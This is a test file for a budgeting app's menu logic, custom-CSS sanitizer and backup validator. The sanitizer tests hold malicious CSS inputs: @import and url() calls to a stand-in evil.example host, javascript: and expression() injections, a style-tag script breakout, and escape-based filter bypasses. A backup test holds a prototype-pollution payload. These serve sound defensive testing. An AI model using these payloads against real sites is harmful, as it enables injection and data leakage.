import { describe, expect, test } from "bun:test";
import {
  BACKUP_SCHEMA_VERSION,
  createBackupPayload,
  MAX_IMPORT_FILE_BYTES,
  MAX_SAFE_MONEY_AMOUNT,
  parseAndValidateBackup,
  serializeBackupJson,
  summarizeBackupCounts,
  validateImportFileSize,
} from "../src/core/backup.ts";
import { sanitizeCustomCss } from "../src/core/cssSanitizer.ts";
import {
  countActiveSettingsPlacements,
  countEnabledMenuSystems,
  createDefaultAccountCategories,
  createDefaultAccounts,
  createDefaultAppSettings,
  createDefaultCategories,
  createDefaultCustomPages,
  findMatchingBudget,
  validateAndNormalizeMenuLayout,
} from "../src/core/db.ts";
import {
  DEFAULT_HOME_PAGE_ID,
  DEFAULT_PIN_ITERATIONS,
  DEFAULT_THEME_COLOR,
} from "../src/core/types.ts";

const NOW = "2026-12-07T10:00:00.000Z";

describe("db: 3系統メニュー不変条件・締め出し防止・カスタムページ同期", () => {
  test("全系統 OFF や有効系統内の設定導線 0 件を自動補正して締め出しを防止する", () => {
    const pages = createDefaultCustomPages(NOW);

    // 1. 全系統 OFF は下タブバー自動 ON ＋設定導線自動 ON へ補正
    const allOff = validateAndNormalizeMenuLayout(
      {
        enableTabBar: false,
        enableLeftDrawer: false,
        enableRightDrawer: false,
        lockMenuEditingWithPin: false,
        items: [
          {
            id: "settings",
            path: "settings",
            label: "設定",
            icon: "settings",
            showInTabBar: false,
            showInLeftDrawer: false,
            showInRightDrawer: false,
            sortOrder: 0,
          },
        ],
      },
      pages,
    );
    expect(countEnabledMenuSystems(allOff)).toBeGreaterThanOrEqual(1);
    expect(allOff.enableTabBar).toBe(true);
    expect(countActiveSettingsPlacements(allOff)).toBeGreaterThanOrEqual(1);

    // 2. 右ドロワーのみ ON で settings が全系統 OFF の場合、右ドロワーに settings を自動 ON 補正
    const rightOnlyNoSettings = validateAndNormalizeMenuLayout(
      {
        enableTabBar: false,
        enableLeftDrawer: false,
        enableRightDrawer: true,
        lockMenuEditingWithPin: false,
        items: [
          {
            id: "settings",
            path: "settings",
            label: "設定",
            icon: "settings",
            showInTabBar: true,
            showInLeftDrawer: true,
            showInRightDrawer: false,
            sortOrder: 0,
          },
        ],
      },
      pages,
    );
    expect(rightOnlyNoSettings.enableRightDrawer).toBe(true);
    expect(countActiveSettingsPlacements(rightOnlyNoSettings)).toBe(1);
    const settingsItem = rightOnlyNoSettings.items.find(
      (i) => i.id === "settings",
    );
    expect(settingsItem?.showInRightDrawer).toBe(true);
  });

  test("カスタムページの追加・変更・削除に応じてメニュー項目が自動同期される", () => {
    const basePages = createDefaultCustomPages(NOW);
    const initial = validateAndNormalizeMenuLayout(undefined, basePages);
    expect(
      initial.items.some(
        (item) =>
          item.id === `page:${DEFAULT_HOME_PAGE_ID}` &&
          item.path === "pages/home" &&
          item.showInTabBar,
      ),
    ).toBe(true);

    // 新規カスタムページを追加
    const addedPages = [
      ...basePages,
      {
        id: "page-saving",
        slug: "saving-plan",
        title: "貯金計画",
        icon: "savings",
        widgets: [],
        sortOrder: 1,
        createdAt: NOW,
        updatedAt: NOW,
      },
    ];
    const syncedAdd = validateAndNormalizeMenuLayout(initial, addedPages);
    const savingItem = syncedAdd.items.find((i) => i.id === "page:page-saving");
    expect(savingItem).toBeDefined();
    expect(savingItem?.path).toBe("pages/saving-plan");
    expect(savingItem?.label).toBe("貯金計画");
    expect(savingItem?.showInLeftDrawer).toBe(true);

    // 削除されたカスタムページはメニューからも自動除去される
    const syncedRemove = validateAndNormalizeMenuLayout(syncedAdd, basePages);
    expect(syncedRemove.items.some((i) => i.id === "page:page-saving")).toBe(
      false,
    );
  });
});

describe("cssSanitizer: カスタム CSS の安全性検証", () => {
  test("安全な CSS 記述はそのまま維持する", () => {
    const safe = `
      .app-toolbar { border-radius: 1.5rem; }
      body { --primary: #3b7960; }
    `;
    const result = sanitizeCustomCss(safe);
    expect(result.removedCount).toBe(0);
    expect(result.css).toContain(".app-toolbar");
    expect(result.css).toContain("--primary: #3b7960");
  });

  test("@import / javascript: / expression( / </style> / 外部 url() を無害化する", () => {
    const malicious = `
      @import url("https://evil.example/leak.css");
      .box {
        background: url("https://evil.example/track?secret=1");
        width: expression(alert(1));
        color: red;
        -moz-binding: url("javascript:alert(1)");
      }
      @im/*hide*/port "https://evil.example/2.css";
      a { content: "ja/*x*/vascript:alert(1)"; }
      </style><script>alert(1)</script>
    `;
    const result = sanitizeCustomCss(malicious);

    expect(result.removedCount).toBeGreaterThan(0);
    expect(result.css.toLowerCase()).not.toContain("@import");
    expect(result.css.toLowerCase()).not.toContain("expression(");
    expect(result.css.toLowerCase()).not.toContain("javascript:");
    expect(result.css.toLowerCase()).not.toContain("</style");
    expect(result.css.toLowerCase()).not.toContain("<script");
    expect(result.css).not.toContain("https://evil.example");
    expect(result.css).toContain("color: red");
  });

  test("[MK-02] 4 種バイパス（未閉じコメント/非16進エスケープ・平文ダミー混在・改行分断@import・image-set）を完全封鎖する", () => {
    // 1. 未閉じコメント & 16 進エスケープ (\XXXXXX + CRLF) & 非 16 進バックスラッシュエスケープ (\i, \u)
    const escapePayload = [
      '@\\i\\m\\p\\o\\r\\t "https://evil.example/nonhex.css";',
      '@im\\000070\r\nort "https://evil.example/hex-crlf.css";',
      '.a { background: \\u\\r\\l("https://evil.example/u.png"); }',
      "/* 未閉じコメントで後続を隠蔽 @import",
    ].join("\n");
    const res1 = sanitizeCustomCss(escapePayload);
    expect(res1.removedCount).toBeGreaterThan(0);
    expect(res1.css.toLowerCase()).not.toContain("import");
    expect(res1.css).not.toContain("evil.example");
    expect(res1.css).not.toContain("/*");

    // 2. 平文ダミー混在 (@import ""; @im\70 ort ...) でデコード検査がスキップされないこと
    const dummyMixPayload =
      '@import ""; @im\\70 ort "https://evil.example/bypass.css"; .safe { color: blue; }';
    const res2 = sanitizeCustomCss(dummyMixPayload);
    expect(res2.removedCount).toBeGreaterThan(0);
    expect(res2.css.toLowerCase()).not.toContain("@import");
    expect(res2.css).not.toContain("evil.example");
    expect(res2.css).toContain("color: blue");

    // 3. 改行分断 @import / @charset / @namespace / behavior / -moz-binding / expression
    const multilinePayload = [
      '@import\n"https://evil.example/newline.css";',
      '@charset\n"UTF-8";',
      '@namespace\nsvg url("http://www.w3.org/2000/svg");',
      ".b { behavior\n:\nurl('evil.htc'); -moz-binding\n:\nurl('https://evil.example/x.xml'); width: expr\\65 ssion(alert(1)); color: green; }",
    ].join("\n");
    const res3 = sanitizeCustomCss(multilinePayload);
    expect(res3.removedCount).toBeGreaterThan(0);
    expect(res3.css.toLowerCase()).not.toContain("@import");
    expect(res3.css.toLowerCase()).not.toContain("@charset");
    expect(res3.css.toLowerCase()).not.toContain("@namespace");
    expect(res3.css.toLowerCase()).not.toContain("behavior");
    expect(res3.css.toLowerCase()).not.toContain("-moz-binding");
    expect(res3.css.toLowerCase()).not.toContain("expression(");
    expect(res3.css).not.toContain("evil.example");
    expect(res3.css).toContain("color: green");

    // 4. image-set(...) / -webkit-image-set(...) の外部 URL・プロトコル相対・data:svg・javascript: を遮断
    const imageSetPayload = [
      '.c1 { background-image: image-set("https://evil.example/a.png" 1x, "https://evil.example/b.png" 2x); }',
      ".c2 { background-image: -webkit-image-set('//evil.example/proto.png' 1x); }",
      '.c3 { background-image: image-set("javascript:alert(1)" 1x); }',
      '.c4 { background-image: image-set("data:image/svg+xml;base64,PHN2Zz4=" 1x); }',
      '.c5 { background-image: \\69 mage-set("https://evil.example/esc.png" 1x); }',
      '.ok { background-image: image-set("data:image/png;base64,iVBORw0KGgo=" 1x); }',
    ].join("\n");
    const res4 = sanitizeCustomCss(imageSetPayload);
    // toolkit-dev/sanitizeCss は遮断理由を種別単位で重複排除するため 1 件以上の遮断理由が返る
    expect(res4.removedCount).toBeGreaterThanOrEqual(1);
    expect(res4.css).not.toContain("evil.example");
    expect(res4.css.toLowerCase()).not.toContain("javascript:");
    expect(res4.css.toLowerCase()).not.toContain("svg+xml");
    // 安全なラスタ data URI の image-set は維持される
    expect(res4.css).toContain("data:image/png;base64,iVBORw0KGgo=");
  });
});

describe("backup: JSON エクスポート・バリデーション（単一最新スキーマ v5）", () => {
  test("全テーブルをシリアライズして再パースできる", () => {
    const accountCategories = createDefaultAccountCategories();
    const accounts = createDefaultAccounts(NOW);
    const categories = createDefaultCategories();
    const customPages = createDefaultCustomPages(NOW);
    const settings = createDefaultAppSettings(NOW, customPages);
    settings.pinHash = "dGVzdGhhc2g=";
    settings.pinSalt = "dGVzdHNhbHQ=";
    settings.pinIterations = DEFAULT_PIN_ITERATIONS;
    settings.customCss = ".card { padding: 1rem; }";

    const json = serializeBackupJson(
      {
        accountCategories,
        accounts,
        categories,
        rawEvents: [
          {
            id: "raw-1",
            source: "manual",
            externalId: null,
            importedAt: NOW,
            occurredDate: "2026-12-07",
            amount: -1200,
            description: "ランチ",
            payee: "定食屋",
            accountId: accounts[0]!.id,
            payload: { type: "expense" },
          },
        ],
        transactions: [
          {
            id: "tx-1",
            date: "2026-12-07",
            type: "expense",
            amount: 1200,
            accountId: accounts[0]!.id,
            categoryId: categories[0]!.id,
            payee: "定食屋",
            description: "ランチ",
            rawEventIds: ["raw-1"],
            createdAt: NOW,
            updatedAt: NOW,
          },
        ],
        budgets: [{ id: "b-1", limitAmount: 50_000 }],
        appSettings: [settings],
        customPages,
      },
      NOW,
    );

    const parsed = parseAndValidateBackup(json);
    const counts = summarizeBackupCounts(parsed);

    expect(parsed.schemaVersion).toBe(BACKUP_SCHEMA_VERSION);
    expect(counts.accountCategories).toBe(5);
    expect(counts.accounts).toBe(4);
    expect(counts.transactions).toBe(1);
    expect(counts.customPages).toBe(1);
    expect(parsed.data.customPages[0]?.widgets.length).toBeGreaterThanOrEqual(
      5,
    );
    expect(parsed.data.appSettings[0]?.pinIterations).toBe(
      DEFAULT_PIN_ITERATIONS,
    );
    expect(parsed.data.appSettings[0]?.customCss).toBe(
      ".card { padding: 1rem; }",
    );
  });

  test("バックアップ復元時に悪意ある customCss を自動サニタイズし、旧スキーマ番号は厳格拒否する", () => {
    const validPayload = {
      schemaVersion: BACKUP_SCHEMA_VERSION,
      appName: "MoneyKeeper",
      exportedAt: NOW,
      data: {
        accountCategories: createDefaultAccountCategories(),
        accounts: createDefaultAccounts(NOW),
        categories: createDefaultCategories(),
        rawEvents: [],
        transactions: [],
        budgets: [],
        customPages: createDefaultCustomPages(NOW),
        appSettings: [
          {
            ...createDefaultAppSettings(NOW),
            themeColor: DEFAULT_THEME_COLOR,
            customCss: '@import "https://evil.test"; body { opacity: 0.9; }',
          },
        ],
      },
    };

    const parsed = parseAndValidateBackup(JSON.stringify(validPayload));
    expect(parsed.schemaVersion).toBe(BACKUP_SCHEMA_VERSION);
    expect(parsed.data.appSettings[0]?.customCss).not.toContain("@import");
    expect(parsed.data.appSettings[0]?.customCss).toContain("opacity: 0.9");

    // 旧スキーマバージョン（v1 / v3 / v4）は拒否される
    expect(() =>
      parseAndValidateBackup(
        JSON.stringify({ ...validPayload, schemaVersion: 1 }),
      ),
    ).toThrow();
    expect(() =>
      parseAndValidateBackup(
        JSON.stringify({ ...validPayload, schemaVersion: 4 }),
      ),
    ).toThrow();
  });

  test("破損 JSON・未知スキーマ・不正レコード・プロトタイプ汚染を拒否する", () => {
    expect(() => parseAndValidateBackup("")).toThrow();
    expect(() => parseAndValidateBackup("{invalid")).toThrow();

    const futureBackup = createBackupPayload({
      accountCategories: [],
      accounts: [],
      categories: [],
      rawEvents: [],
      transactions: [],
      budgets: [],
      appSettings: [],
      customPages: [],
    });
    const badVersionJson = JSON.stringify({
      ...futureBackup,
      schemaVersion: 999,
    });
    expect(() => parseAndValidateBackup(badVersionJson)).toThrow();

    const badTxJson = JSON.stringify({
      schemaVersion: BACKUP_SCHEMA_VERSION,
      appName: "MoneyKeeper",
      data: {
        accounts: [],
        categories: [],
        rawEvents: [],
        transactions: [{ id: "t1", date: "not-a-date", type: "expense" }],
      },
    });
    expect(() => parseAndValidateBackup(badTxJson)).toThrow();

    const protoPollutedJson = `{"schemaVersion":${BACKUP_SCHEMA_VERSION},"appName":"MoneyKeeper","data":{"__proto__":{"polluted":true},"accounts":[],"categories":[],"rawEvents":[],"transactions":[]}}`;
    expect(() => parseAndValidateBackup(protoPollutedJson)).toThrow();
  });

  test("[MK-03][MK-06][MK-08] 空 accounts・範囲外 pinIterations・巨大金額・ファイル上限超過を厳格拒否する", () => {
    // 1. accounts が空配列（0 件）のバックアップを拒否
    const emptyAccountsJson = JSON.stringify({
      schemaVersion: BACKUP_SCHEMA_VERSION,
      appName: "MoneyKeeper",
      data: {
        accounts: [],
        categories: createDefaultCategories(),
        rawEvents: [],
        transactions: [],
      },
    });
    expect(() => parseAndValidateBackup(emptyAccountsJson)).toThrow();

    // 2. pinIterations の下限未満・上限超過・小数を拒否
    const baseData = {
      accountCategories: createDefaultAccountCategories(),
      accounts: createDefaultAccounts(NOW),
      categories: createDefaultCategories(),
      rawEvents: [],
      transactions: [],
    };
    for (const badIter of [1, 99_999, 600_001, 1_000_000_000, 210_000.5]) {
      const badIterJson = JSON.stringify({
        schemaVersion: BACKUP_SCHEMA_VERSION,
        appName: "MoneyKeeper",
        data: {
          ...baseData,
          appSettings: [
            {
              ...createDefaultAppSettings(NOW),
              pinHash: "dGVzdGhhc2g=",
              pinSalt: "dGVzdHNhbHQ=",
              pinIterations: badIter,
            },
          ],
        },
      });
      expect(() => parseAndValidateBackup(badIterJson)).toThrow();
    }

    // 3. 金額・残高・予算上限の許容上限超過（1 兆円超）を拒否
    const hugeAmount = MAX_SAFE_MONEY_AMOUNT + 1;
    const hugeAccountJson = JSON.stringify({
      schemaVersion: BACKUP_SCHEMA_VERSION,
      appName: "MoneyKeeper",
      data: {
        ...baseData,
        accounts: [
          {
            ...createDefaultAccounts(NOW)[0],
            initialBalance: hugeAmount,
          },
        ],
      },
    });
    expect(() => parseAndValidateBackup(hugeAccountJson)).toThrow();

    const hugeTxJson = JSON.stringify({
      schemaVersion: BACKUP_SCHEMA_VERSION,
      appName: "MoneyKeeper",
      data: {
        ...baseData,
        transactions: [
          {
            id: "tx-huge",
            date: "2026-12-07",
            type: "expense",
            amount: hugeAmount,
            accountId: "acc-cash",
            payee: "",
            description: "",
            rawEventIds: [],
            createdAt: NOW,
            updatedAt: NOW,
          },
        ],
      },
    });
    expect(() => parseAndValidateBackup(hugeTxJson)).toThrow();

    const hugeBudgetJson = JSON.stringify({
      schemaVersion: BACKUP_SCHEMA_VERSION,
      appName: "MoneyKeeper",
      data: {
        ...baseData,
        budgets: [{ id: "b-huge", limitAmount: hugeAmount }],
      },
    });
    expect(() => parseAndValidateBackup(hugeBudgetJson)).toThrow();

    // 4. インポートファイル 16 MB 上限検証
    expect(validateImportFileSize(MAX_IMPORT_FILE_BYTES)).toBeNull();
    expect(validateImportFileSize(MAX_IMPORT_FILE_BYTES + 1)).not.toBeNull();
  });

  test("[MK-19] 同一 (yearMonth, categoryId) スコープの既存予算検索が正確に一致する", () => {
    const budgets = [
      { id: "b-all", limitAmount: 100_000 },
      { id: "b-food-all", categoryId: "cat-exp-food", limitAmount: 30_000 },
      {
        id: "b-food-dec",
        categoryId: "cat-exp-food",
        yearMonth: "2026-12",
        limitAmount: 40_000,
      },
    ];
    expect(findMatchingBudget(budgets, undefined, undefined)?.id).toBe("b-all");
    expect(findMatchingBudget(budgets, "cat-exp-food", undefined)?.id).toBe(
      "b-food-all",
    );
    expect(findMatchingBudget(budgets, "cat-exp-food", "2026-12")?.id).toBe(
      "b-food-dec",
    );
    expect(
      findMatchingBudget(budgets, "cat-exp-food", "2026-11"),
    ).toBeUndefined();
  });
});
